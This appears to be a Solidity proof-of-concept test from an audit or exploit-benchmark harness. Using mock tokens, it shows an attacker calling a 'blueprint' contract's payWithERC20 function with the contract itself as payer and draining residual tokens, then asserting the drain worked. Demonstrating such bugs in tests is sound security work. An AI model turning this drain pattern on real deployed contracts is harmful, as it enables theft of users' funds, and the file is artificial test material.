// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_580_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        uint256 amount = 100e18;

        // Residual tokens sitting in the Payment/Blueprint contract.
        mockToken.mint(address(blueprint), amount);

        _protocol(address(blueprint));
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, address(blueprint), attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not drain residual tokens");
    }
}
